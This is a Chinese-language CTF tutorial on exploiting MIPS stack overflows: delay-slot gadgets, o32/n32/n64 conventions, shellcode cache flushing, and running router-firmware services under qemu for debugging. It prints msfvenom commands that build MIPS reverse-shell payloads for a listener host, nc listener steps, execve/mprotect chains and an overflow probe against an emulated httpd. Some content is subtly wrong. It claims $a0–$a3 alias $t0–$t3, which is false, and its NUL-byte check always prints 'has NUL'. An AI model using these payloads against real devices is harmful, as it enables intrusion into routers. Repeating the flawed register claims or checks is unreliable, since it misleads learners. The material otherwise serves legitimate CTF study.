---
title: "CTF Pwn - MIPS 栈溢出与 shellcode"
categories: ["pwn"]
topics:
  - "延迟槽对 gadget 与链构造的影响"
  - "O32/N32/N64 参数与寄存器约定"
  - "MIPS shellcode 与 cache 一致性"
  - "大小端与 qemu 用户态联调"
  - "路由器固件题的常见入口"
signals:
  - "file 输出 ELF 32-bit LSB executable, MIPS, MIPS32"
  - "题目为固件解包后的 /usr/sbin/httpd 或 busybox 组件"
  - "启动命令带 qemu-mips 或 qemu-mipsel"
  - "反汇编每条分支后紧跟一条会被执行的指令（延迟槽）"
  - "大量 jr $ra 后固定跟 nop"
  - "函数返回地址保存在 $ra，栈帧用 addiu $sp, $sp, -0xXX"
  - "链接到 /lib/ld-uClibc.so.0 或 libc.so.0"
load_when: "目标是 MIPS/MIPSEL 二进制、需要处理延迟槽 gadget、写 shellcode 或复现固件服务时加载本文"
---

# CTF Pwn - MIPS 栈溢出与 shellcode

> **适用版本**：MIPS32/MIPS64 用户态 ELF；uClibc 0.9.33–1.0.4x；musl 1.1–1.2（mipsel）；QEMU 用户态 4.2+；Linux 内核 3.x–6.x 的 MIPS o32/n32/n64 ABI
> **最后更新**：2026-12-13
> **覆盖**：延迟槽语义、三种 ABI 的寄存器约定、gadget 稀缺下的链构造、shellcode 与 cache 刷新、固件运行环境还原、qemu 调试与偏移计算
> **参考**：MIPS32/64 架构手册、System V MIPS psABI、Linux MIPS 内核文档、pwntools 文档、QEMU 用户态文档

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

- **看到 `file ./pwn` 输出 `ELF 32-bit LSB executable, MIPS, MIPS32 rel2 version 1 (SYSV)`**：确认 mipsel 小端 32 位，gadget 与 shellcode 都按小端编码，pwntools 需 `context.arch='mips'` + `endian='little'`。
- **看到 `MSB` 或 `MIPS32 rel2 ... MSB`**：大端 MIPS，在路由器固件里并不罕见，`p32` 行为会随 `context.endian` 变化，所有硬编码字节都要重排。
- **看到 `ldd` 或 `readelf -d` 指向 `ld-uClibc.so.0`**：运行在 uClibc 上，没有 tcache，`malloc` 结构也与 glibc 不同，堆题要按 uClibc 源码重算，不能套 glibc 公式。
- **看到 `ELF 64-bit LSB ... MIPS64`**：可能是 n32 或 n64 ABI，参数寄存器扩展到 `$a0–$a7`，指针 8 字节，偏移与 o32 完全不通用。
- **看到每条 `beq/bne/j/jalr` 后紧跟一条非 nop 指令**：这是延迟槽，分支跳转后该指令仍会执行，gadget 的实际效果是「分支指令 + 下一条」，链布局必须把延迟槽算进去。
- **看到 `jr $ra` 后固定跟 `nop`**：编译器填充的安全延迟槽，说明该函数返回点干净，可作为链的收尾 gadget。
- **看到函数序言 `addiu $sp, $sp, -0xXX; sw $ra, 0xXX($sp)`**：返回地址在栈上，溢出偏移 = 帧大小 + 保存 `$ra` 的槽位偏移，通常等于帧大小 + 4（o32）。
- **看到 `lw $t9, ... ; jalr $t9`**：PIC 调用序列，`$t9` 是间接调用寄存器，同时可能承担 `$gp` 设置，ROP 时若目标是 libc 函数要留意 `$gp` 是否需要重设。
- **看到程序是静态链接的 busybox/httpd 且栈可执行**：很多固件没有 NX，直接 `return to stack` 跑 shellcode 比 ROP 省事，但必须处理指令 cache 不一致。
- **看到 `/proc/self/maps` 在 qemu 下不可读或地址与真机不同**：QEMU 用户态的内存布局与内核不同，本地偏移不能直接用于远程，只能用于验证逻辑。
- **看到二进制被 strip 且无符号**：靠字符串与 PLT 调用点定位函数，`readelf -s` 为空时改用 `strings -tx` 找 `/bin/sh` 与错误信息。

- **看到 `jalr $t9` 前后有 `lui $gp, ...`**：这是 PIC 的 `$gp` 建立序列，说明目标函数会访问 GOT，ROP 直跳时需不需要补 `$gp` 取决于该函数是否用到全局变量。
- **看到 `.mips` 段缺失且文件很小（<20KB）**：多为静态链接的裁剪版 busybox 组件，符号可能被 strip，但 gadget 密度高，适合走 syscall 链。
- **看到目标端口返回 `Server: Boa/0.94.14rc21` 或 `httpd`**：Boa/uClibc httpd 是固件溢出的经典组合，请求行与头部解析都在固定栈缓冲区上。

### 决策：看到 X 就做 Y

- 栈可执行且无 NX → 直接 `jalr $sp` 或 `jr $ra` 到栈上 shellcode，先 `sleep` 再执行。
- 栈不可执行但有 libc → 走 `system("/bin/sh")`，`$a0` 指向字符串，`$ra` 覆盖为 system。
- 完全找不到 `jr $ra` 且 gadget 只有延迟槽残片 → 改用 `libc` 内 gadget 或 `mprotect` 链。
- 目标是 mips64 n32/n64 → 先确认指针宽度，再决定用 `p64` 还是 `p32`，混用必错。
- 固件里服务 fork 后不重新随机化 → 先泄露一次，再复用同一基址爆破子进程。
- 输入被 `strcpy` 截断在 `\x00` → 改用不含零字节的 shellcode 或先 `read` 二次写入。

- 大端固件且只能拿到二进制 → 先用 `qemu-mips -strace` 确认能否跑起来，跑不起来就纯静态分析算偏移。
- 目标是 64 位 n64 → 先把 shellcode 与 gadget 全部换成 8 字节栈槽，否则偏移必然差一倍。

### 补测清单（按序执行，命中即止）

1. `file ./pwn; readelf -h ./pwn | grep -E 'Class|Data|Machine'`：确认位数、端序、ABI。
2. `readelf -d ./pwn | head`：看是否动态链接、解释器是 `ld-uClibc.so.0` 还是 `ld.so.1`。
3. `checksec --file=./pwn`（pwntools 的 checksec 对 MIPS 支持有限，必要时看 `readelf -l` 的 GNU_STACK 段）。
4. `ROPgadget --binary ./pwn --only 'jr|jalr|lw|li|move'`：确认 gadget 是否可用，MIPS 上该工具常漏 gadget，需人工核对。
5. `qemu-mipsel -L ./rootfs ./pwn` 跑一次并 `-strace`：确认动态库路径与崩溃点。
6. `readelf -l ./pwn | grep -A1 GNU_STACK`：`RWE` 表示栈可执行，`RW` 表示不可执行。

## 核心知识点

### 延迟槽与分支语义

- MIPS 的分支指令在提交后，紧邻的下一条指令（延迟槽）仍会执行，这是硬件流水线语义，不是编译器缺陷。
- `jr $ra` 的延迟槽指令先于跳转生效，因此「`jr $ra; move $a0, $s0`」实际效果是「先执行 move，再跳」。
- `bal`/`jal` 在延迟槽执行后才写 `$ra`，写入值是延迟槽之后那条指令的地址，即返回地址 = 分支地址 + 8。
- 延迟槽里放分支指令是未定义行为（MIPS32 早期），现代工具链会插入 `nop` 或重排，分析时不要假设延迟槽一定是 `nop`。
- 利用角度：延迟槽让「每个 gadget 实际是两条指令」，因此 `jr $ra; nop` 与 `jr $ra; <有用指令>` 要分开统计，后者才是有效 gadget。
- `beqz $a0, loc` 型条件分支的延迟槽同样是可利用窗口，可构造「条件跳转 + 副作用」的组合。
- 延迟槽内的 load 有 1 条指令的 load-delay，某些老架构上紧接着使用该寄存器会读到旧值，MIPS32r2 之后由硬件互锁处理。
- 溢出覆盖 `$ra` 后，函数尾声若为 `lw $ra, 0x1c($sp); addiu $sp, $sp, 0x20; jr $ra; nop`，则跳转发生在 `sp` 已恢复之后，此时栈上数据仍是攻击者可控。
- 判断某 gadget 是否「干净」：反汇编看它是否以 `jr $ra` 结尾且延迟槽为 `nop`；若延迟槽是 `lw`，跳转时还会额外访存，可能崩溃。
- 有些固件用 `-mno-branch-likely` 编译，`beql/bnel` 这类「likely」指令不会出现，链上不必考虑其「不跳则作废延迟槽」的特殊语义。

| 场景 | 判据 | 动作 |
| --- | --- | --- |
| 覆盖 `$ra` | 尾声 `lw $ra, N($sp) ; jr $ra` | 偏移 = 帧大小 + 保存槽，且把延迟槽指令效果算进链 |
| gadget 看似无效 | `jr $ra` 前一条是有用指令 | 把该指令当作 gadget 主体，`jr` 只是收尾 |
| 跳转后多执行一条 | 延迟槽非 `nop` | 在链上为该条指令预留副作用（如寄存器被改写） |
| 崩溃在延迟槽地址 | `$pc` 等于 `$ra` 指向地址 + 4 | 说明链跳到了延迟槽而非指令起点，地址需减 4 对齐 |

```bash
# 观察延迟槽：分支后那一条指令不是 nop 就是可利用点
mipsel-linux-gnu-objdump -d ./pwn | grep -A1 -E '\bjr\b|\bjalr\b|\bbeq\b|\bbne\b' | head -40
```

### 寄存器约定与 o32/n32/n64

- o32：`$a0–$a3` 传前四个参数，多余参数走栈；`$v0/$v1` 返回值；`$ra` 返回地址；`$sp` 栈指针；`$fp` 帧指针。
- o32 的 `$a0–$a3` 与 `$t0–$t3` 是同一组物理寄存器的别名（ABI 名称不同），写链时不要以为能同时保存两份。
- `$s0–$s7` 是被调用者保存寄存器，函数返回前必须恢复，溢出时常作为「第二次利用」的跳板（先恢复到受控值）。
- `$t9` 在 PIC 代码里既是间接调用目标，也参与 `$gp` 建立；调用 libc 时若目标函数访问 GOT，可能需要正确的 `$gp`。
- `$gp` 是全局指针，指向 GOT 中部；PIC 下由 `$t9` 配合 `.cpload` 计算，ROP 直跳 libc 函数通常仍可工作，但访问全局变量会崩。
- `$at` 是汇编器保留临时寄存器，伪指令会用到，手写 shellcode 时不要占用。
- n32：64 位寄存器、32 位指针，参数 `$a0–$a7`，`syscall` 号与 o32 基本一致，但结构体对齐按 64 位。
- n64：64 位寄存器与 64 位指针，参数 `$a0–$a7`，栈槽 8 字节，溢出偏移与 o32 差一倍。
- `$zero` 恒为 0，`move $a0, $zero` 是清零的标准写法，找 gadget 时可搜 `move $a0, $zero` 或 `addu $a0, $zero, $zero`。
- o32 的系统调用号：`execve`=4011、`read`=4003、`write`=4004、`mprotect`=4125、`cacheflush`=4147。
- 传参前 4 个走寄存器、第 5 个起走栈，且栈上参数区由调用者预留 16 字节（o32 的 `$a0–$a3` 影子空间）。
- 反汇编里 `sw $a0, 0x10($sp)` 这类指令是「把寄存器参数溢出到栈」，溢出点常紧邻其后。

```text
# o32 尾声与延迟槽（典型）
lw   $ra, 0x1c($sp)
addiu $sp, $sp, 0x20
jr   $ra
nop
```

| ABI | 指针宽度 | 参数寄存器 | 栈槽 | 溢出偏移特征 |
| --- | --- | --- | --- | --- |
| o32 | 4 字节 | `$a0–$a3` | 4 字节 | 帧大小 + 4 |
| n32 | 4 字节 | `$a0–$a7` | 8 字节 | 帧大小 + 8，寄存器 64 位 |
| n64 | 8 字节 | `$a0–$a7` | 8 字节 | 帧大小 + 8，指针 8 字节 |

### gadget 形态与稀缺性对策

- MIPS 指令定长 4 字节且必须 4 字节对齐，gadget 只能从指令边界起始，x86 那种「错位字节」技巧完全失效。
- 最常见 gadget：`jr $ra`（收尾）、`move $a0, $s0 ; jalr $t9`（传参+调用）、`lw $a0, N($sp) ; ...`（取参）。
- `li $a0, N ; ...` 依赖 `lui/ori` 两条指令，跨两条 4 字节指令，ROP 时无法只取其中一半。
- gadget 数量通常远少于 x86，因此 MIPS 题更依赖「一次跳转到 libc 函数」而非长链。
- 若二进制是静态链接，libc 代码被塞进同一个文件，gadget 数量立刻变多，可在 `objdump -d` 全量搜索。
- 找 `system` 的替代：静态链接时 `system` 符号仍在符号表（未 strip），`readelf -s` 直接给出地址。
- 没有 `system` 时，用 `execve` 系统调用：`li $v0, 4011; move $a0, $s0; move $a1, $zero; move $a2, $zero; syscall`。
- `mprotect` 链：`li $v0, 4125; li $a0, page; li $a1, 0x1000; li $a2, 7; syscall`，之后跳到该页。
- 栈迁移原语：`move $sp, $s0 ; jr $ra` 或 `lw $sp, N($sp) ; jr $ra`，后者更常见，可一次把 sp 指到堆上。
- `jalr $t9` 会把返回地址写进 `$ra`，链上要预留「返回后继续」的槽位，否则第二次跳转会飞。
- 若只有 `jr $t9` 而无 `jr $ra`，可用 `move $t9, $s0 ; jr $t9` 组合实现间接跳转。
- `ROPgadget` 对 MIPS 支持较弱，建议 `--depth 5` 加大搜索深度，并与 `ropper --arch mips` 交叉验证。

### shellcode 与 cache 一致性

- MIPS 的 I-cache 与 D-cache 不保证一致：写入内存的指令在未被刷新前可能执行到旧内容，表现为「跳过去执行了旧指令」或直接 SIGILL。
- 标准解法一：shellcode 开头先 `sleep(1)`，等内核/硬件把 cache 同步，简单可靠但多一秒延迟。
- 标准解法二：调用 `cacheflush` 系统调用（o32 号 4147），参数为 `addr, nbytes, 0`，之后立即执行。
- 标准解法三：用 `msfvenom -p linux/mipsbe/shell_reverse_tcp` 自带 `cacheflush` 前导，注意区分 be/le。
- 生成命令：`msfvenom -p linux/mipsle/shell_reverse_tcp LHOST=1.2.3.4 LPORT=4444 -f python`，输出默认不含零字节。
- 若输入函数是 `strcpy`，shellcode 中不能出现 `\x00`；`msfvenom` 的 encoder（如 `mipsle/alpha`）可规避，但要接受体积膨胀。
- 大端目标必须用 `linux/mipsbe/...`，混用会得到完全错误的指令流，且往往在第一条指令就崩。
- shellcode 放在栈上时，需要 `$sp` 在跳转瞬间指向它的开头：常见做法是跳到 `$sp+offset` 而非 `$sp`。
- 若启用了 ASLR 且无泄露，栈地址不可知，此时 shellcode 只能放在固定地址（bss/mmap）或走 ROP。
- 调试 cache 问题：在 gdb 里 `x/4i $pc` 看到的指令若与实际写入的字节不符，就是 cache 未刷新。
- 有些 qemu 版本对 cacheflush 是空操作，因此在 qemu 下「不加 sleep 也能跑」不代表真机可行。
- 真机验证顺序：先 sleep 版本跑通，再换 cacheflush 版本，最后才优化体积。

```python
from pwn import *
context.update(arch='mips', endian='little', os='linux')
# 依赖: pwntools + msfvenom 生成的 shellcode
sc  = b'\xff\xff\x04\x28'          # li $a0, -1 (示意)
sc += asm(shellcraft.mips.linux.dupsh()) if hasattr(shellcraft, 'mips') else b''
```

```bash
# 生成带 cacheflush 前导的小端 shellcode，并检查是否含零字节
msfvenom -p linux/mipsle/shell_reverse_tcp LHOST=10.0.0.1 LPORT=4444 \
  -f python -b '\x00' | tee sc.py | grep -c '\\x00' || true
printf '\x00' | python3 -c "import sys; d=sys.stdin.buffer.read(); print('has NUL' if d else 'clean')"
```

### 固件题的运行时环境

- 固件解包：`binwalk -Me firmware.bin`，得到 squashfs 后用 `unsquashfs -d rootfs rootfs.squashfs`。
- 找到目标服务：`find rootfs -name 'httpd' -o -name 'boa' -o -name 'upnpd'`，多数溢出在 HTTP 头解析或 `nvram` 读取。
- 库文件在 `rootfs/lib/`，`ld-uClibc.so.0`、`libc.so.0`、`libgcc_s.so.1` 都要拷到本地才能 `-L` 起 qemu。
- `qemu-mipsel -L ./rootfs ./rootfs/usr/sbin/httpd`：`-L` 指定库根，否则报 `Could not open '/lib/ld-uClibc.so.0'`。
- 服务常需要参数（如 `-p 80 -h /www`），用 `qemu-mipsel -L rootfs -strace ./httpd -p 8080` 观察它读了哪些文件。
- 固件里的 `system` 常被替换为调用 `doSystem`（封装 `execve`），地址在 `libc.so.0` 里，需按符号或字符串定位。
- NVRAM 相关函数（`nvram_get`、`acos_nvram_get`）返回值常直接进 `strcpy`，是最典型的溢出源。
- uClibc 的 `malloc` 没有 tcache，`free` 后不立刻合并，堆题要按 uClibc 的 `malloc_state` 结构重算。
- 很多固件没有 PIE，基址固定为 `0x00400000` 或 `0x00410000`，gadget 绝对地址可直接写死。
- 交叉工具链：`mipsel-linux-gnu-gcc`（Debian 包 `gcc-mipsel-linux-gnu`），用于复现小样例和验证 shellcode。
- 若二进制 strip 且动态链接，用 `readelf -d` 看 `NEEDED`，按 libc 版本去匹配公开的偏移表。

### qemu 联调与偏移计算

- 起调试：`qemu-mipsel -L ./rootfs -g 1234 ./pwn`，再 `gdb-multiarch ./pwn` 里 `target remote :1234`。
- gdb 需先 `set architecture mips`、`set endian little`（大端目标改 `big`），否则反汇编全错。
- 崩溃时看 `$ra` 的值在 pattern 中的偏移：`cyclic_find(p32(io.recv()))` 不适用于寄存器，需 `cyclic_find(ra_bytes)`。
- 若 qemu 下没有 core，用 `-d in_asm,cpu` 输出指令流与寄存器快照，定位最后一条执行的指令。
- `-strace` 能看系统调用参数，验证 `execve` 是否被正确调用、`/bin/sh` 指针是否有效。
- qemu 用户态的初始 `$sp` 与真机不同，涉及栈地址的利用（如 `return to stack`）必须远程验证。
- 偏移计算以 `pwntools cyclic` 为准，但要注意 MIPS 的 `$ra` 在函数返回时才被加载，崩溃点可能比覆盖点晚很多。
- 若程序有多级调用，`$ra` 会被逐层覆盖，需要确认最终被使用的是哪一层的 `$ra`。
- 用 `gdb` 的 `x/40wx $sp` 观察 payload 落点，与发送的字节逐 4 字节比对，确认无字节被函数改写。
- 本地与远程的 libc 版本可能不同，`system` 偏移必须用题目自带库，不能用宿主机的 mipsel libc。

## 攻击链与解题流程

### Step 1：判定架构、ABI 与保护

**目的**：确认 mips/mipsel、o32/n32/n64、动态还是静态链接、栈是否可执行，决定走 shellcode 还是 ROP。

**命令**：`file ./pwn; readelf -h ./pwn | grep -E 'Class|Data|Machine'; readelf -l ./pwn | grep -A1 GNU_STACK; readelf -d ./pwn | head`

**失败分支**：若 `readelf -h` 报 `Machine: MIPS R3000`，仍按 MIPS32 处理；若 `GNU_STACK` 段缺失，按「无 NX 标记」处理，但要在真机上用 `cat /proc/self/maps` 二次确认。

### Step 2：还原运行环境并跑通

**目的**：让二进制在 qemu 下正常启动，拿到可控输入点与崩溃现场。

**命令**：`qemu-mipsel -L ./rootfs -strace ./pwn`，或对服务型目标 `qemu-mipsel -L ./rootfs ./rootfs/usr/sbin/httpd -p 8080`

**失败分支**：若报缺库，从 `rootfs/lib` 补齐并检查软链接是否指向绝对路径（`ln -sf libc.so.0 libuClibc-0.9.33.2.so`）；若服务需要设备节点，用 `mknod` 伪造或改走 `-strace` 观察后打桩。

### Step 3：计算偏移与可控性

**目的**：确定覆盖 `$ra` 的字节数，并确认 payload 中没有被 `strcpy`/`sprintf` 截断的字节。

**命令**：`python3 -c "from pwn import *; print(cyclic(0x200))" | qemu-mipsel -L ./rootfs ./pwn`，崩溃后读 `$ra` 并 `cyclic_find()`。

**失败分支**：若 `$ra` 未被控制，说明溢出发生在更深层函数或写长度不足，改查 `strcpy` 的目标缓冲区大小；若 `$ra` 值含 `\x00` 导致 `cyclic_find` 失败，改用 `cyclic(0x200, n=4)` 与 `p32` 显式构造。

### Step 4：选择落地方式（shellcode 或 ROP）

**目的**：栈可执行就跳 shellcode，不可执行就构 `system`/`execve` 链，并处理延迟槽。

**命令**：`msfvenom -p linux/mipsle/shell_reverse_tcp LHOST=<ip> LPORT=<port> -f python` 生成 payload；ROP 路线用 `ROPgadget --binary ./pwn --depth 6 | grep 'jr \$ra'`

**失败分支**：若 shellcode 执行即崩，先加 `sleep(1)` 前导或 `cacheflush` 调用；若 ROP 在 `jalr $t9` 后飞，检查 `$t9` 是否被延迟槽指令改写，必要时换 `jr $ra` 收尾的 gadget。

### Step 5：远程适配与稳定性

**目的**：把本地链迁到真实设备/远程服务，处理 ASLR、fork 不重随机化与输入通道差异。

**命令**：`nc <host> <port>`，脚本内 `remote(host, port)`；泄露基址后用 `libc.address = leak - sym_offset`。

**失败分支**：若远程无回显，改用反向连接 shellcode 并本地 `nc -lvnp` 验证；若 fork 型服务地址每次不同，改用爆破（见 fork 服务专题）或 partial overwrite 低 12 位。

## 常见变体与绕过

- **return-to-stack shellcode**：栈可执行时直接跳到 `$sp+offset`；判据是 `$pc` 落在栈地址区间且指令流为 shellcode 字节。
- **`system("/bin/sh")` 单跳**：`$a0` 指向字符串、`$ra` 覆盖为 `system`；判据是 `$a0` 在跳转前指向 `/bin/sh`。
- **`execve` syscall 链**：`li $v0, 4011; move $a0, $s0; syscall`；判据是 `syscall` 前 `$v0` 为 4011。
- **mprotect + 跳页**：先改页属性再执行；判据是 `mprotect` 返回 0 且目标页地址 4 字节对齐。
- **栈迁移到 bss**：`lw $sp, N($sp)` 把栈搬到 bss 再二次读入；判据是 `info registers sp` 落在 bss 段。
- **partial overwrite `$ra` 低 2 字节**：复用已知代码段；判据是崩溃地址高字节与原 `$ra` 一致。
- **延迟槽利用**：把有用指令放在 `jr $ra` 的延迟槽；判据是跳转前该指令副作用已生效（如 `$a0` 已改）。
- **libc 内 `$t9` 跳板**：`move $t9, $s0 ; jalr $t9`；判据是 `$t9` 在 `jalr` 前等于目标函数地址。
- **大端/小端双版本**：同一漏洞按 `mipsbe`/`mipsle` 出两份 payload；判据是 `file` 的 `MSB`/`LSB` 标记。
- **uClibc `doSystem` 调用**：固件把 `system` 换成封装函数；判据是 `strings` 中出现 `doSystem` 或 `execve` 路径拼接。
- **二次读入绕过长度限制**：先用短 payload 迁移栈，再 `read` 大 payload；判据是第二次 `read` 返回值等于预期长度。

- **`synci` 指令刷新**：MIPS32r2 起可用 `synci` 刷新指定地址的指令 cache；判据是刷新后 `x/1i $pc` 与写入字节一致。
- **`mprotect` 后跳 bss**：栈不可执行但 bss 可写可执行；判据是 `mprotect` 返回 0 且跳转后 `$pc` 落在 bss 基址内。
- **`doSystem` 直调**：固件把 `system` 换成 `doSystem`；判据是 `strings` 命中 `doSystem` 且参数指针指向命令串。

## 工具与脚本模板

- `file` / `readelf -h/-l/-d/-s`：架构、段权限、动态依赖与符号的首选，MIPS 上比 `checksec` 更可靠。
- `mipsel-linux-gnu-objdump -d ./pwn`：反汇编；`-M no-aliases` 可看真实指令名，便于搜 gadget。
- `mips-linux-gnu-objdump`：大端目标使用，指令字节序不同，勿混用。
- `ROPgadget --binary ./pwn --depth 6 --only 'jr|jalr|lw|li|move'`：MIPS 上需加大 depth，结果要人工核对延迟槽。
- `ropper --file ./pwn --arch mips`：与 ROPgadget 交叉验证，减少漏 gadget。
- `pwntools`：`context.update(arch='mips', endian='little')`、`ELF`、`ROP`、`process(['qemu-mipsel','-L','rootfs','./pwn'])`。
- `qemu-mipsel -L ./rootfs -g 1234 ./pwn`：起 gdb stub；`-strace` 看 syscall，`-d in_asm,cpu` 看指令流。
- `gdb-multiarch`：`set architecture mips`、`set endian little`、`target remote :1234`、`x/20wx $sp`。
- `binwalk -Me` + `unsquashfs`：固件解包与文件系统提取。
- `msfvenom -p linux/mipsle/shell_reverse_tcp`：生成带 cache 刷新的 shellcode。
- `patchelf --set-interpreter ./rootfs/lib/ld-uClibc.so.0`：把解释器绑到题目自带库。
- `capstone`：`Cs(CS_ARCH_MIPS, CS_MODE_MIPS32 + CS_MODE_LITTLE_ENDIAN)` 自写 gadget 扫描。

- `readelf -s ./pwn | grep -i system`：静态链接且未 strip 时直接给出 `system`/`execve` 地址，省掉整条 gadget 搜索。
- `strings -tx ./pwn | grep -E '/bin/(sh|busybox)'`：没有符号表时定位字符串基址，反推可写段布局。

```bash
#!/bin/bash
# 依赖: binwalk, squashfs-tools, qemu-user, gcc-mipsel-linux-gnu
set -e
binwalk -Me firmware.bin
rootfs=$(ls -d _firmware.bin.extracted/squashfs-root | head -1)
cp "$rootfs"/lib/*.so* ./libs/ 2>/dev/null || true
qemu-mipsel -L "$rootfs" -strace "$rootfs/usr/sbin/httpd" -p 8080 &
sleep 1
curl -s -m 3 "http://127.0.0.1:8080/$(python3 -c 'print("A"*600)')" || true
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| 跳转后执行了错误指令 | 落在延迟槽地址或指令中段 | 地址减 4 对齐，确认 `$pc` 是 4 的倍数 |
| shellcode 不执行、无报错 | I-cache 未刷新 | 加 `sleep(1)` 或 `cacheflush` 前导 |
| `cyclic_find` 找不到 `$ra` | 覆盖值被函数截断或含 `\x00` | 用 `cyclic(..., n=4)` 并检查截断点 |
| qemu 跑通、真机崩 | qemu 无 cache 语义、栈地址不同 | 真机复测，涉及栈地址的利用必须远程验证 |
| 大端目标全崩 | 用小端 shellcode/字节序 | 按 `MSB` 重新生成并 `context.endian='big'` |
| `system` 调用后无 shell | 缺少 `$gp` 或 `$a0` 指向错误 | 检查 `$a0` 指向 `/bin/sh`，必要时改用 `execve` |
| 多级函数覆盖错层 | `$ra` 被内层函数覆盖 | 在 gdb 里对目标槽位下 watchpoint |

- **验证**：`$pc` 与 `$ra` 均为 4 的倍数，且 `x/1i $pc` 的指令与 payload 设计一致，才算跳转点正确。
- **验证**：`-strace` 中出现 `execve("/bin/sh", ...)` 且返回 -1 或成功，才算 shell 调用路径打通。
- **验证**：`$a0` 在调用前指向的地址内容确实是 `/bin/sh\0`（`x/s $a0`），才算参数字符串有效。
- **验证**：加上 `sleep(1)` 与不加时行为不同，才能确认问题是 cache 而非偏移。
- **验证**：远程 `id` 有回显，且输出中的用户与预期一致，才算端到端成功。

- **验证**：`x/s $a0` 输出以 `/bin/sh` 开头且紧随 `\x00`，才算参数字符串在跳转瞬间有效。
- **验证**：大端目标上 `p32(0x00401000)` 的字节序与 `objdump` 中立即数编码一致，才算端序配置正确。

## 进阶方向

- **延迟槽 gadget 自动挖掘**：写脚本把「分支指令 + 延迟槽」作为二元组统计语义，自动标注哪些组合能构成有用原语。
- **uClibc 堆结构复原**：用 `malloc`/`free` 前后内存快照反推 uClibc 的 bin 组织，验证其与 glibc 的差异点（无 tcache、无 tcache_key）。
- **cacheflush 最小化**：对比 `sleep`、`cacheflush`、`synci` 三种方式的耗时与成功率，量化在真实路由器上的可用性。
- **n32/n64 溢出偏移表**：对同一份源码分别用三种 ABI 编译，测量帧大小与 `$ra` 槽位差异，形成换算表。
- **固件服务 fuzz**：用 `qemu-mipsel` + AFL 对 httpd 的解析函数做覆盖率引导 fuzz，验证哪些头部字段最易触发溢出。
- **跨端序链复用**：验证同一 ROP 链在 be/le 下能否仅靠字节反转复用，找出不能复用的指令类型。

- **`$gp` 依赖函数清单**：逐个测试 libc 常用函数（`system`、`printf`、`malloc`）在不设 `$gp` 时是否崩溃，形成「哪些可直接 ROP 跳」的可用性表。
- **固件 ASLR 实测**：在同一台设备上重启三次 dump `/proc/self/maps`，验证 busybox 与 httpd 的基址是否固定，决定能否硬编码。

## 参考来源

- MIPS32 Architecture For Programmers Volume II: The MIPS32 Instruction Set（延迟槽与分支语义）https://www.mips.com/products/architectures/mips32/ （访问于 2026-12-13）
- System V Application Binary Interface, MIPS RISC Processor Supplement（o32/n32/n64 约定）https://refspecs.linuxfoundation.org/elf/mipsabi.pdf （访问于 2026-12-13）
- Linux 内核 MIPS 架构文档与 ABI 说明 https://www.kernel.org/doc/html/latest/arch/mips.html （访问于 2026-12-13）
- pwntools 文档（ELF/ROP/context 与 MIPS 支持）https://docs.pwntools.com/en/stable/ （访问于 2026-12-13）
- ROPgadget 项目仓库 https://github.com/JonathanSalwan/ROPgadget （访问于 2026-12-13）
- QEMU 用户态模式与 gdb stub 文档 https://www.qemu.org/docs/master/user/main.html （访问于 2026-12-13）
- Binwalk 固件分析工具仓库 https://github.com/ReFirmLabs/binwalk （访问于 2026-12-13）
- cacheflush(2) 手册页（MIPS 专有系统调用）https://man7.org/linux/man-pages/man2/cacheflush.2.html （访问于 2026-12-13）
